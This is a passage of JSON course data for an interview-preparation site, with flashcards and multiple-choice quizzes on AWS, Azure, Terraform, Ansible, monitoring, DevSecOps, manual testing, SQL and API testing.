all."},{"q":"A message fails five times. Where should it go?","o":["Back to the front","To a dead-letter queue","It's deleted","To SNS"],"a":1,"e":"And set an alarm there."},{"q":"\"We may lose at most 15 minutes of data.\" That's the…","o":["RTO","SLA","RPO","SLO"],"a":2,"e":"RTO is the time until it runs again."},{"q":"Which service tells you who deleted a security group?","o":["CloudWatch","CloudTrail","Inspector","GuardDuty"],"a":1,"e":"It records the API calls."},{"q":"In which region must a certificate for CloudFront be?","o":["The region of the origin","Mumbai","us-east-1","Any"],"a":2,"e":"CloudFront only looks there."},{"q":"A Lambda in a public subnet can't reach the internet. Why?","o":["Wrong runtime","It never gets a public address and needs NAT","Too little memory","Missing IAM role"],"a":1,"e":"Use a private subnet with a NAT gateway."},{"q":"One message of an SQS batch fails, and all come back. What helps?","o":["A larger batch","Partial batch responses","SNS","More memory"],"a":1,"e":"Report only the failed ids."}],"id":"aws","title":"AWS","meta":"IAM, VPC, CloudFront, serverless, scenarios","lead":"The AWS services that interviews ask about, and how to choose between them: IAM, networks, compute, storage, databases and queues, up to designing for failure and cost."},{"n":31,"secs":[{"k":"","id":"az-core","h":"Azure structure, Entra ID and RBAC","cards":[["Identity without a password for an app in Azure","Managed identity"],["Protect a resource from being deleted","A <code>CanNotDelete</code> lock"],["Azure's name for an AWS account","Subscription (roughly)"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"az-net","h":"Azure networking","cards":[["Global HTTP entry with CDN and WAF","Azure Front Door"],["SSH without a public address","Azure Bastion"],["Recommended way out for private subnets","NAT Gateway"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"az-compute","h":"Compute, AKS and storage","cards":[["Swap two versions in App Service","Deployment slots"],["Cloud identity for a pod in AKS","Workload ID"],["Central place for secrets in Azure","Key Vault"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"az-devops","h":"Azure DevOps and Bicep","cards":[["Access from a pipeline to Azure","Service connection"],["Readable language for ARM","Bicep"],["Deployment mode that deletes what's missing","<code>Complete</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"az-trouble","h":"Azure situations: what would you do?","cards":[["Log of all management actions","Activity Log"],["Query language of Log Analytics","KQL"],["Is the region itself down?","Azure Service Health"]],"iq":[0,0,0,0,0]}],"quiz":[{"q":"What's the border for billing in Azure?","o":["Resource group","Tenant","Subscription","Region"],"a":2,"e":"It's comparable to an AWS account."},{"q":"An app in Azure needs access to Key Vault. What's best?","o":["A client secret","A managed identity","An account key","A certificate in the code"],"a":1,"e":"Azure manages the credentials."},{"q":"Contributor, but no access to the blobs. Why?","o":["The role is too new","Data access needs a data role","Blobs are always public","A lock is set"],"a":1,"e":"For example Storage Blob Data Reader."},{"q":"What limits which regions may be used?","o":["RBAC","Azure Policy","NSG","Locks"],"a":1,"e":"It applies to everyone."},{"q":"In an NSG, which rule wins?","o":["The last one","The strictest","The matching one with the lowest number","Deny always"],"a":2,"e":"Rules are checked by priority."},{"q":"A new VNet in 2026: a VM can't reach the internet. Why?","o":["A bug","New subnets are private by default","The NSG blocks DNS","It needs a public DNS zone"],"a":1,"e":"Add a NAT Gateway."},{"q":"What does a private endpoint need to work by name?","o":["A public address","Private DNS","ExpressRoute","A larger subnet"],"a":1,"e":"Otherwise the name leads to the public address."},{"q":"Which service is a global HTTP entry with a CDN?","o":["Load Balancer","Application Gateway","Front Door","NAT Gateway"],"a":2,"e":"Application Gateway is regional."},{"q":"A is peered with B, and B with C. Can A reach C?","o":["Yes","No","Only over HTTPS","Only in one region"],"a":1,"e":"Peering isn't transitive."},{"q":"After a slot swap, production uses the test database. What was forgotten?","o":["A restart","The slot setting","A lock","A policy"],"a":1,"e":"Mark values that belong to one environment."},{"q":"How do you release with approval in Azure DevOps?","o":["A variable","An environment with an approval check","A longer script","A second agent"],"a":1,"e":"It can't be removed in the YAML."},{"q":"What does Bicep not need?","o":["Parameters","A subscription","A state file","Types"],"a":2,"e":"Azure itself is the truth."},{"q":"Who deleted the resource group? Where do you look?","o":["Service Health","Activity Log","Network Watcher","Cost analysis"],"a":1,"e":"It keeps 90 days."}],"id":"azure","title":"Azure","meta":"Entra ID, networking, AKS, Azure DevOps","lead":"Azure for interviews, also if you come from AWS: identities and RBAC, networks, compute and storage, Azure DevOps pipelines, Bicep and troubleshooting."},{"n":32,"secs":[{"k":"","id":"tf-core","h":"Infrastructure as code with Terraform","cards":[["Show changes without doing them","<code>terraform plan</code>"],["File that fixes provider versions","<code>.terraform.lock.hcl</code>"],["Open-source fork of Terraform","OpenTofu"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"tf-state","h":"State: the part that goes wrong","cards":[["Lock the state in S3 without DynamoDB","<code>use_lockfile = true</code>"],["Take over an existing resource","<code>import</code> block"],["Stop managing a resource but keep it","<code>removed</code> with <code>destroy = false</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"tf-lang","h":"Loops, conditions and lifecycle","cards":[["Optional resource","<code>count = var.enabled ? 1 : 0</code>"],["Subnet 3 as /24 from a /16","<code>cidrsubnet(\"10.0.0.0/16\", 8, 3)</code>"],["Try out expressions","<code>terraform console</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"tf-modules","h":"Modules and environments","cards":[["Pass a value out of a module","<code>output</code>"],["Check syntax and types without cloud access","<code>terraform validate</code>"],["Tests for Terraform code","<code>*.tftest.hcl</code> with <code>terraform test</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"tf-build","h":"Build a small network step by step","cards":[["Read the zones of a region","<code>data \"aws_availability_zones\"</code>"],["Subnet number 3 with 8 more bits","<code>cidrsubnet(cidr, 8, 3)</code>"],["NAT gateway belongs in a","Public subnet"]],"iq":[0,0,0,0,0]},{"k":"","id":"tf-team","h":"Terraform in a team, drift and Ansible","cards":[["Difference between code and reality","Drift"],["Same result when run again","Idempotent"],["Ansible task that runs only after a change","Handler"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"tf-trouble","h":"Terraform problems: what would you do?","cards":[["Show only what changed in reality","<code>terraform plan -refresh-only</code>"],["Copy of the state before a repair","<code>terraform state pull &gt; backup.tfstate</code>"],["Break a cycle between security groups","Rules as separate resources"]],"iq":[0,0,0,0,0]}],"quiz":[{"q":"What does terraform plan do?","o":["Creates resources","Shows what would change","Deletes the state","Formats the code"],"a":1,"e":"Nothing is changed."},{"q":"What does -/+ mean?","o":["Change in place","Delete and create again","No change","Import"],"a":1,"e":"Dangerous for databases."},{"q":"How do you read an existing VPC that isn't managed here?","o":["resource","data","output","moved"],"a":1,"e":"A data source only reads."},{"q":"Where does Terraform keep the link between code and real resources?","o":["In the provider","In Git","In the state","In variables"],"a":2,"e":"Protect it, because it may contain secrets."},{"q":"How do you lock state in S3 today?","o":["With a DynamoDB table only","use_lockfile = true","With Git","It can't be locked"],"a":1,"e":"The DynamoDB arguments are deprecated."},{"q":"You renamed a resource in the code. How do you avoid deleting it?","o":["ignore_changes","A moved block","prevent_destroy","-target"],"a":1,"e":"Terraform then updates only the state."},{"q":"Three similar resources with fixed names. Which is best?","o":["count","for_each","Copy and paste","A provisioner"],"a":1,"e":"Keys stay stable when one is removed."},{"q":"What does sensitive = true do?","o":["Encrypts the state","Hides the value in the output","Deletes the value","Asks for a password"],"a":1,"e":"It's still in the state."},{"q":"What protects a database from being deleted by apply?","o":["ignore_changes","prevent_destroy","depends_on","sensitive"],"a":1,"e":"The plan fails then."},{"q":"Apply fails after half of the resources. What now?","o":["State is empty, start again","Automatic rollback","Fix the cause and apply again","Run destroy"],"a":2,"e":"The created ones are in the state."},{"q":"What is drift?","o":["A slow plan","An old provider","A difference between code and reality","A locked state"],"a":2,"e":"Usually caused by changes by hand."},{"q":"Why apply a saved plan in CI?","o":["It's faster only","Exactly the reviewed changes are made","It skips the lock","It hides secrets"],"a":1,"e":"If the state is newer, Terraform refuses it."},{"q":"Which tool mainly configures existing machines?","o":["Terraform","CloudFormation","Ansible","OpenTofu"],"a":2,"e":"Over SSH, with idempotent modules."},{"q":"A \"public\" subnet has no internet, although the gateway and route table exist. What's missing?","o":["An elastic IP","The route table association","A NAT gateway","A module"],"a":1,"e":"Otherwise the main route table applies."},{"q":"The plan shows changes to see what was edited by hand, without proposing new resources. Which option?","o":["-target","-destroy","-refresh-only","-upgrade"],"a":2,"e":"It compares only state and reality."}],"id":"terraform","title":"Terraform","meta":"Plan, state, modules, a full VPC example","lead":"Terraform for interviews: what plan and apply do, how to protect the state, for_each or count, modules and environments, working in a team, and where Ansible fits in."},{"n":33,"secs":[{"k":"","id":"an-core","h":"Ansible basics: inventory, playbooks, modules","cards":[["Show changes without making them","<code>--check --diff</code>"],["List of servers and groups","Inventory"],["Run tasks as root","<code>become: true</code>"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"an-vars","h":"Variables, conditions and templates","cards":[["Strongest way to set a variable","<code>-e key=value</code>"],["Try, catch, finally in Ansible","<code>block</code>, <code>rescue</code>, <code>always</code>"],["Template language of Ansible","Jinja2"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"an-roles","h":"Roles, Vault and structure","cards":[["Encrypt a file for Git","<code>ansible-vault</code>"],["Test a role in a container","Molecule"],["Version list for collections","<code>requirements.yml</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"an-scale","h":"Rolling updates and many servers","cards":[["Update in groups","<code>serial</code>"],["Run a task on another machine","<code>delegate_to</code>"],["Run waiting handlers now","<code>meta: flush_handlers</code>"]],"iq":[0,0,0,0,0,0]}],"quiz":[{"q":"What does Ansible need on the servers?","o":["An agent","SSH and Python","Docker","A database"],"a":1,"e":"Nothing stays installed."},{"q":"A task reports \"ok\". What does it mean?","o":["It was changed","The desired state was already there","It was skipped","It failed"],"a":1,"e":"That's idempotence."},{"q":"When does a handler run?","o":["Immediately","Always at the end","At the end, only if notified by a change","Before the tasks"],"a":2,"e":"And only once."},{"q":"Which variable source always wins?","o":["Role defaults","group_vars","host_vars","-e on the command line"],"a":3,"e":"Extra vars are strongest."},{"q":"Where do settings belong that users of a role should change?","o":["vars/main.yml","defaults/main.yml","handlers","meta"],"a":1,"e":"They're the easiest to override."},{"q":"A command task only reads, but shows \"changed\". What do you add?","o":["ignore_errors","changed_when: false","become: true","register"],"a":1,"e":"It then counts as ok."},{"q":"What does serial: 2 do?","o":["Two tasks at once","Two retries","Two hosts at a time go through the play","Two playbooks"],"a":2,"e":"For rolling updates."},{"q":"Your health check after an update tests the old process. What's missing?","o":["More forks","meta: flush_handlers","A longer delay","gather_facts"],"a":1,"e":"Handlers normally run at the end."},{"q":"Which command shows changes without making them?","o":["--syntax-check","--list-tasks","--check --diff","--step"],"a":2,"e":"It's like a plan."},{"q":"What does ansible-vault do?","o":["Rotates passwords","Encrypts files","Stores keys in the cloud","Creates users"],"a":1,"e":"It isn't a secret server."},{"q":"Servers are created by autoscaling. Which inventory fits?","o":["A static file","A dynamic one from the cloud","None","localhost"],"a":1,"e":"A plugin asks for the current list."},{"q":"By default, with how many hosts does Ansible work in parallel?","o":["1","5","20","All"],"a":1,"e":"Raise forks for more."}],"id":"ansible","title":"Ansible","meta":"Playbooks, variables, roles, rolling updates","lead":"Ansible for interviews: idempotent tasks and handlers, which variable wins, roles and Vault, and updating hundreds of servers without downtime."},{"n":34,"secs":[{"k":"","id":"mo-basics","h":"Metrics, logs and traces","cards":[["Method for services: rate, errors, duration","RED"],["Method for resources","USE"],["One step in a trace","A span"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"mo-prom","h":"Prometheus and PromQL","cards":[["Growth per second of a counter","<code>rate()</code>"],["p95 from a histogram","<code>histogram_quantile(0.95, …)</code>"],["Groups and sends alarms","Alertmanager"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"mo-grafana","h":"Dashboards and alert routing","cards":[["Show only the five worst series","<code>topk(5, …)</code>"],["Alarm that always fires on purpose","Dead man's switch"],["Quiet during planned work","Silence"]],"iq":[0,0,0,0,0]},{"k":"","id":"mo-logs","h":"Logging and tracing in practice","cards":[["Header that carries the trace id","<code>traceparent</code>"],["One JSON object per log line","Structured logging"],["Agent on every node in Kubernetes","DaemonSet"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"mo-slo","h":"SLOs, error budgets and good alerts","cards":[["Goal you set for yourself","SLO"],["100% minus SLO","Error budget"],["Instructions for an alarm","Runbook"]],"iq":[0,0,0,0,0,0,0],"play":1},{"k":"","id":"mo-incident","h":"Incidents and postmortems","cards":[["Leads an incident but doesn't repair","Incident commander"],["Analysis without blame","Blameless postmortem"],["Break something on purpose to learn","Chaos engineering"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"mo-load","h":"Load tests and capacity","cards":[["Test for leaks over many hours","Soak test"],["Stop calling a failing service","Circuit breaker"],["Refuse some requests to save the rest","Load shedding"]],"iq":[0,0,0,0,0,0],"play":1}],"quiz":[{"q":"Which signal shows where in a chain of services time is lost?","o":["Metrics","Logs","Traces","Alerts"],"a":2,"e":"Each step is a span."},{"q":"Which isn't one of the four golden signals?","o":["Latency","Errors","Cost","Saturation"],"a":2,"e":"The fourth one is traffic."},{"q":"Why look at p99 instead of the average?","o":["It's easier","It shows the slow requests the average hides","It needs less storage","It's always lower"],"a":1,"e":"A few very slow requests hardly change the average."},{"q":"Which metric type only goes up?","o":["Gauge","Counter","Histogram bucket size","Summary"],"a":1,"e":"It's used with rate."},{"q":"What does rate(x[5m]) return?","o":["The total","The last value","The average growth per second","The highest value"],"a":2,"e":"Restarts are handled."},{"q":"Which label ruins a Prometheus server?","o":["status","method","region","user_id"],"a":3,"e":"Each value creates new time series."},{"q":"Why first rate and then sum?","o":["Shorter query","Otherwise a restart looks like a jump","sum needs rates","It doesn't matter"],"a":1,"e":"rate must see each counter on its own."},{"q":"Where do apps in containers write logs?","o":["To files","To stdout","To Prometheus","To etcd"],"a":1,"e":"The platform collects them."},{"q":"You want to keep every failed trace and 1% of the others. Which sampling?","o":["Head","Tail","None","Random"],"a":1,"e":"The decision is made at the end."},{"q":"What's an SLO?","o":["A contract with customers","An internal goal for reliability","A measured value","An alarm"],"a":1,"e":"The contract is the SLA."},{"q":"99.9% in 30 days allows how much downtime?","o":["4 minutes","43 minutes","4 hours","7 hours"],"a":1,"e":"0.1% of 43,200 minutes."},{"q":"Which alarm is worth a call at night?","o":["CPU over 80%","A pod restarted","Many payments fail","Disk at 60%"],"a":2,"e":"It hurts users and needs action now."},{"q":"What comes first in an incident?","o":["The cause","Limiting the damage","The postmortem","New features"],"a":1,"e":"For example with a rollback."},{"q":"What does blameless mean?","o":["Nobody is responsible","Look for weaknesses in the system, not guilty people","No report","Only managers write it"],"a":1,"e":"So people tell the whole truth."},{"q":"The whole cluster is down, and 200 follow-up alarms arrive. What avoids that?","o":["Silence","Inhibition","A shorter for","More dashboards"],"a":1,"e":"The larger alarm suppresses the smaller ones."},{"q":"200 requests per second take 0.4 seconds. How many are active at once?","o":["20","50","80","500"],"a":2,"e":"Little's law: 200 × 0.4."}],"id":"monitoring","title":"Monitoring and Incidents","meta":"Prometheus, Grafana, SLOs, load tests","lead":"How you know that a service works, and what you do when it doesn’t: metrics, PromQL, logs and traces, SLOs and error budgets, good alerts, incidents and postmortems."},{"n":35,"secs":[{"k":"","id":"ds-shift","h":"Security in the whole process","cards":[["Likelihood that a hole is exploited","EPSS"],["Checklist for threat modelling","STRIDE"],["Scans the running app from outside","DAST"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ds-secrets","h":"Managing secrets","cards":[["How long a Vault secret is valid","The lease"],["Encrypt secrets for Git","SOPS"],["Safe order for rotation","Create, switch, check, delete"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ds-policy","h":"Policy as code and runtime security","cards":[["Built-in policy check in Kubernetes","ValidatingAdmissionPolicy"],["Watches system calls in containers","Falco"],["Technology behind many runtime tools","eBPF"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ds-cloud","h":"Hardening and compliance","cards":[["Concrete secure settings for a system","CIS Benchmark"],["A key that encrypts keys","Envelope encryption"],["Standard for card payments","PCI DSS"]],"iq":[0,0,0,0,0,0]}],"quiz":[{"q":"What does shift left mean?","o":["Deploy later","Find problems earlier","Use more tools","Move servers"],"a":1,"e":"It's cheaper in design and code."},{"q":"Which check finds a known hole in a library?","o":["SAST","DAST","SCA","Threat modelling"],"a":2,"e":"It compares your dependencies."},{"q":"Which check tests the running app from outside?","o":["SAST","DAST","SCA","SBOM"],"a":1,"e":"It doesn't see the code."},{"q":"Which finding comes first?","o":["CVSS 9.8 in a test tool","CVSS 7.5, actively exploited and reachable","The oldest one","The one with the longest name"],"a":1,"e":"Real risk counts."},{"q":"What does STRIDE help with?","o":["Releases","Threat modelling","Load tests","Backups"],"a":1,"e":"Spoofing, tampering and so on."},{"q":"What's the best secret?","o":["A long one","One in Vault","None, thanks to workload identity","One in Git, encrypted"],"a":2,"e":"Nothing can leak."},{"q":"What's special about dynamic secrets?","o":["They're public","They're created on request and expire","They never change","They're in the image"],"a":1,"e":"A leak does little harm."},{"q":"How do you rotate a password without downtime?","o":["Change it at night","Keep two valid for a while","Restart everything","Delete the old one first"],"a":1,"e":"Create, switch, check, delete."},{"q":"Why check policies at the cluster's entrance too, and not only in CI?","o":["It's faster","Changes can be made without CI","CI can't read YAML","It saves money"],"a":1,"e":"For example with kubectl."},{"q":"A pod was hacked. What's the first step?","o":["Delete it","Isolate it and save evidence","Scale up","Write a blog post"],"a":1,"e":"You need to find the way in."},{"q":"What does Falco watch?","o":["Costs","Git commits","System calls on the nodes","DNS records"],"a":2,"e":"Unusual behaviour is reported."},{"q":"What is envelope encryption?","o":["Two passwords","A key encrypts the data key","TLS twice","Encrypted mail"],"a":1,"e":"The main key stays in KMS."},{"q":"Where should audit logs be kept?","o":["On the same server","In a separate account","In the app's database","In Git"],"a":1,"e":"An attacker can't delete them there."}],"id":"devsecops","title":"DevSecOps","meta":"Scans, secrets, policies, compliance","lead":"Security as part of delivery: which check fits where, sorting thousands of findings, secrets and Vault, policy as code, a running attack, and audits."},{"n":36,"secs":[{"k":"","id":"dv-cases","h":"Production scenarios","cards":[["First question in every incident","What changed?"],["Data deleted by mistake: where to restore?","Into a second database, then copy the rows back"],["Four steps of a good answer","Limit the damage, find facts, repair, prevent"]],"iq":[0,0,0,0,0]},{"k":"","id":"dv-design","h":"Designing a platform","cards":[["Three parts of a good reason","Choice, reason, price"],["Prepared way for a common task","Golden path"],["First eight minutes of a design round","Questions"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"dv-code","h":"The scripting round","cards":[["Growing pauses with a random part","Exponential backoff with jitter"],["Run commands safely in Python","<code>subprocess.run([...], check=True)</code>"],["Show what would happen","<code>--dry-run</code>"]],"iq":[0,0,0,0,0],"play":1},{"k":"","id":"dv-talk","h":"Your experience: culture and behaviour","cards":[["STAR","Situation, task, action, result"],["Settles the argument between speed and stability","An error budget"],["Three criteria for automation","How often, how long, how dangerous"]],"iq":[0,0,0,0,0,0]}],"quiz":[{"q":"Errors rise right after a release. What do you do first?","o":["Debug in production","Roll back","Add servers","Write to the customers' lawyers"],"a":1,"e":"Users come first."},{"q":"\"Nobody deployed anything.\" What do you ask?","o":["Nothing","What else changed: config, certificates, traffic, nodes?","Who's guilty?","When's lunch?"],"a":1,"e":"Code is only one kind of change."},{"q":"The database disk will be full in 50 minutes. First step?","o":["Find the cause","Delete logs by hand","Enlarge the disk","Restart"],"a":2,"e":"It buys time."},{"q":"A colleague deleted rows by mistake. Where do you restore the backup?","o":["Over the production database","Into a second database","On a laptop","Nowhere"],"a":1,"e":"Then copy back the missing rows."},{"q":"How do you begin a design interview?","o":["With Kubernetes","With questions and numbers","With costs","With a logo"],"a":1,"e":"Requirements decide the design."},{"q":"Four services, no operations team. What fits first?","o":["Kubernetes with a mesh","A managed container service","Own hardware","Three clouds"],"a":1,"e":"It can still change later."},{"q":"What are the three parts of a good decision?","o":["Tool, version, logo","Choice, reason, price","Who, when, where","Fast, cheap, new"],"a":1,"e":"Say what it costs too."},{"q":"Your script gets status 404. Should it retry?","o":["Yes","No","Forever","Only once an hour"],"a":1,"e":"Retry timeouts, 429 and 5xx."},{"q":"Why add a random part to retry pauses?","o":["For security","So that clients don't all come back together","It's required by HTTP","To save memory"],"a":1,"e":"It's called jitter."},{"q":"What should a dangerous cleanup script do by default?","o":["Delete quickly","Only show what it would delete","Ask the CEO","Nothing"],"a":1,"e":"A dry run."},{"q":"Which part of a STAR answer is the longest?","o":["Situation","Task","Action","Result"],"a":2,"e":"What did you do, and why?"},{"q":"Developers want speed, operations want stability. What helps to decide?","o":["Seniority","A vote","An error budget","A longer meeting"],"a":2,"e":"Numbers decide."}],"id":"devops-rounds","title":"DevOps Scenarios and Rounds","meta":"Outages, platform design, scripting, stories","lead":"The rounds that decide: production scenarios, designing a platform in 45 minutes, the scripting task, and telling your own experience well."},{"n":37,"secs":[{"k":"","id":"mt-basics","h":"Testing basics: principles, levels and types","cards":[["Are we building the right thing?","Validation"],["Most bugs are in a few modules","Defect clustering"],["Test with real users outside the company","Beta testing"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"mt-design","h":"Test design: fewer tests, more bugs","cards":[["One value per group","Equivalence partitioning"],["Where most input mistakes are","At the boundaries"],["Every pair of values at least once","Pairwise testing"]],"viz":"boundary","iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"mt-cases","h":"Test cases, plans and coverage","cards":[["Links requirements and tests","Traceability matrix"],["When may testing begin?","Entry criteria"],["Risk =","How likely × how bad"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"mt-bugs","h":"Bug reports, severity and the bug life cycle","cards":[["How bad is it?","Severity"],["How soon do we fix it?","Priority"],["Bugs found only after release","Defect leakage"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"mt-agile","h":"Testing in agile teams","cards":[["Given, When, Then","Acceptance criteria as examples"],["Explore with a goal and a time limit","Session-based testing"],["Learn from production","Shift right"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"mt-nonfunc","h":"Beyond functions: security, accessibility, compatibility","cards":[["Standard for web accessibility","WCAG 2.2"],["See others' data by changing an id","IDOR"],["Minimum contrast for normal text","4.5 to 1"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"mt-practice","h":"How would you test this? Login, lift and more","cards":[["First step for \"how would you test X?\"","Ask who uses it and what for"],["Check after a payment","Order, payment and stock match"],["Ten minutes of time: what first?","The path with the highest risk"]],"iq":[0,0,0,0,0]}],"quiz":[{"q":"What does validation check?","o":["That the code follows the specification","That it's what the user needs","That the code compiles","That the server is fast"],"a":1,"e":"Verification asks if we build it right."},{"q":"Which test decides whether a new build is worth testing?","o":["Regression","Smoke","Beta","Unit"],"a":1,"e":"Broad and shallow."},{"q":"A field accepts 1 to 50. Which are the best edge values?","o":["1, 25, 50","0, 1, 50, 51","5, 10, 50","2, 49"],"a":1,"e":"The values at and next to the edges."},{"q":"Four yes-or-no conditions: how many rules has the full decision table?","o":["4","8","16","32"],"a":2,"e":"2 to the power of 4."},{"q":"Who decides about priority in the end?","o":["The tester","The developer","The product owner","The customer service"],"a":2,"e":"Testers suggest the severity."},{"q":"A crash in a report used once a year. How is it rated?","o":["Low severity, high priority","High severity, low priority","High in both","Low in both"],"a":1,"e":"Bad damage, but not urgent."},{"q":"What does a traceability matrix connect?","o":["Bugs and developers","Requirements and tests","Servers and builds","Sprints and people"],"a":1,"e":"It shows gaps and affected tests."},{"q":"\"Tests wear out\" means…","o":["Computers get old","The same tests stop finding new bugs","Testers get tired","Test data expires"],"a":1,"e":"Change data and paths."},{"q":"When should acceptance criteria be written?","o":["After the code","During the review","Before development","After the release"],"a":2,"e":"By product, development and testing together."},{"q":"Two bugs found in one session: how many tickets?","o":["One","Two","None","One per sprint"],"a":1,"e":"Otherwise one gets forgotten."},{"q":"By changing an id in the address, you see another customer's order. What is it?","o":["A display error","A serious access-control bug","A cache problem","Normal"],"a":1,"e":"It's called IDOR."},{"q":"What do you do first for \"how would you test a lift\"?","o":["List 50 cases","Ask who uses it and which rules apply","Automate it","Test the maximum weight"],"a":1,"e":"Questions show order in your thinking."},{"q":"What shows gaps in testing best?","o":["Number of test cases","Bugs that escaped to production","Number of testers","Lines of code"],"a":1,"e":"Find out why each slipped through."}],"id":"manual-testing","title":"Manual Testing","meta":"Principles, test design, bugs, agile","lead":"The basics every testing round starts with: levels and types, choosing test values, writing cases and bug reports, agile teams, and how to test anything."},{"n":38,"secs":[{"k":"","id":"sq-select","h":"SQL for testers: select, filter, group","cards":[["Find rows without a value","<code>IS NULL</code>"],["Replace NULL with another value","<code>COALESCE(city, 'unknown')</code>"],["Ranking where equal values share a place without gaps","<code>DENSE_RANK()</code>"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"sq-joins","h":"Joins and subqueries","cards":[["What's missing on the right side","<code>LEFT JOIN … WHERE o.id IS NULL</code>"],["Newest row of each group","<code>ROW_NUMBER() OVER (PARTITION BY …)</code>"],["Put results together with duplicates","<code>UNION ALL</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sq-checks","h":"Testing data: what to check in the database","cards":[["Rows in A that aren't in B","<code>EXCEPT</code> (Oracle: <code>MINUS</code>)"],["All or nothing","Atomicity"],["Data type for money","<code>DECIMAL</code>"]],"iq":[0,0,0,0,0,0]}],"quiz":[{"q":"Which clause filters groups?","o":["WHERE","HAVING","ORDER BY","ON"],"a":1,"e":"After GROUP BY."},{"q":"How do you find rows without a city?","o":["city = NULL","city IS NULL","city = '' only","NOT city"],"a":1,"e":"NULL is never equal to anything."},{"q":"What does COUNT(city) leave out?","o":["Duplicates","Rows where city is NULL","Empty tables","Nothing"],"a":1,"e":"COUNT(*) counts all rows."},{"q":"How do you find duplicates?","o":["ORDER BY","GROUP BY with HAVING COUNT(*) > 1","DISTINCT","LIMIT 2"],"a":1,"e":"Group the columns that should be unique."},{"q":"Which join finds customers without orders?","o":["INNER JOIN","CROSS JOIN","LEFT JOIN with IS NULL","UNION"],"a":2,"e":"Nothing on the right side gives NULL."},{"q":"A condition for the right table in a LEFT JOIN belongs…","o":["in WHERE","in ON","in HAVING","in SELECT"],"a":1,"e":"In WHERE it becomes an INNER JOIN."},{"q":"After joining order items, the revenue is too high. Why?","o":["NULL","Each order appears once per item","A missing index","Wrong date"],"a":1,"e":"Sum first, then join."},{"q":"Which one removes a table completely?","o":["DELETE","TRUNCATE","DROP","UPDATE"],"a":2,"e":"Including its structure."},{"q":"Which query shows rows that are in the source but not in the target?","o":["UNION","EXCEPT","JOIN","COUNT"],"a":1,"e":"MINUS in Oracle."},{"q":"Source and target have the same number of rows. What's proven?","o":["Everything","Only the number","The content","The sums"],"a":1,"e":"Compare the contents too."},{"q":"\"All or nothing\" is which letter of ACID?","o":["A","C","I","D"],"a":0,"e":"Atomicity."},{"q":"Which type fits money?","o":["FLOAT","DECIMAL","TEXT","BOOLEAN"],"a":1,"e":"FLOAT rounds."}],"id":"sql-testing","title":"SQL for Testers","meta":"Queries, joins, data checks, ETL","lead":"The SQL that testers are asked: filtering and grouping, duplicates and second highest values, joins, and checking data after an action or an ETL job."},{"n":39,"secs":[{"k":"","id":"ap-basics","h":"What to check in an API","cards":[["Created successfully","201"],["Too many requests","429"],["Same effect if sent twice","Idempotent"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ap-postman","h":"Postman: from request to collection","cards":[["Run a collection on the command line","Newman"],["Store a value for the next request","<code>pm.environment.set(\"id\", …)</code>"],["One run for each line of a CSV","Data file with the runner"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ap-auto","h":"API tests in code: Java and Python","cards":[["Many inputs for one pytest test","<code>@pytest.mark.parametrize</code>"],["Take a value out of a REST Assured answer","<code>.extract().path(\"id\")</code>"],["Cleaning up in pytest","After <code>yield</code> in the fixture"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ap-adv","h":"Authentication, contracts and mocks","cards":[["Fake server for a missing partner","WireMock"],["Consumer-driven contracts","Pact"],["Accepted, result comes later","202"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ap-cases","h":"API situations: what would you do?","cards":[["Best attachment for an API bug","The request as cURL"],["Find one request in the logs","Trace id"],["Stable sorting for pages","Sort by date and id"]],"iq":[0,0,0,0,0]}],"quiz":[{"q":"Which code fits \"created successfully\"?","o":["200","201","204","302"],"a":1,"e":"Often with a Location header."},{"q":"The token is missing. Which code?","o":["400","401","403","404"],"a":1,"e":"The server doesn't know who you are."},{"q":"Which method isn't idempotent?","o":["GET","PUT","DELETE","POST"],"a":3,"e":"Sent twice, it creates two."},{"q":"Wrong input leads to a 500. What is it?","o":["Correct","A bug: it should be 400 or 422","A network problem","A test error"],"a":1,"e":"The server must check input."},{"q":"In Postman, where do addresses for local and staging belong?","o":["In the requests","In environments","In tests","In the collection name"],"a":1,"e":"Then you only switch."},{"q":"What runs a Postman collection in a pipeline?","o":["Selenium","Newman","JMeter","Pact"],"a":1,"e":"Or the Postman CLI."},{"q":"Where does cleaning up belong in pytest?","o":["End of the test","After yield in the fixture","In assert","In requirements.txt"],"a":1,"e":"It runs after failures too."},{"q":"What's the risk of requests without a timeout?","o":["Wrong data","The test can hang forever","Slower answers","A 429"],"a":1,"e":"requests has no default limit."},{"q":"Which tool checks consumer-driven contracts?","o":["Newman","Pact","Grid","Allure"],"a":1,"e":"The provider verifies them in its own pipeline."},{"q":"A JWT's content is…","o":["Encrypted","Only encoded and signed","Random","Always secret"],"a":1,"e":"Anyone can read it."},{"q":"An endpoint answers 202. What do you check next?","o":["Nothing","The status, until it's finished or time runs out","The CSS","The same request again"],"a":1,"e":"The work is done later."},{"q":"It works in Postman but not in the browser. What do you suspect?","o":["The database","CORS","DNS","The keyboard"],"a":1,"e":"Only browsers enforce 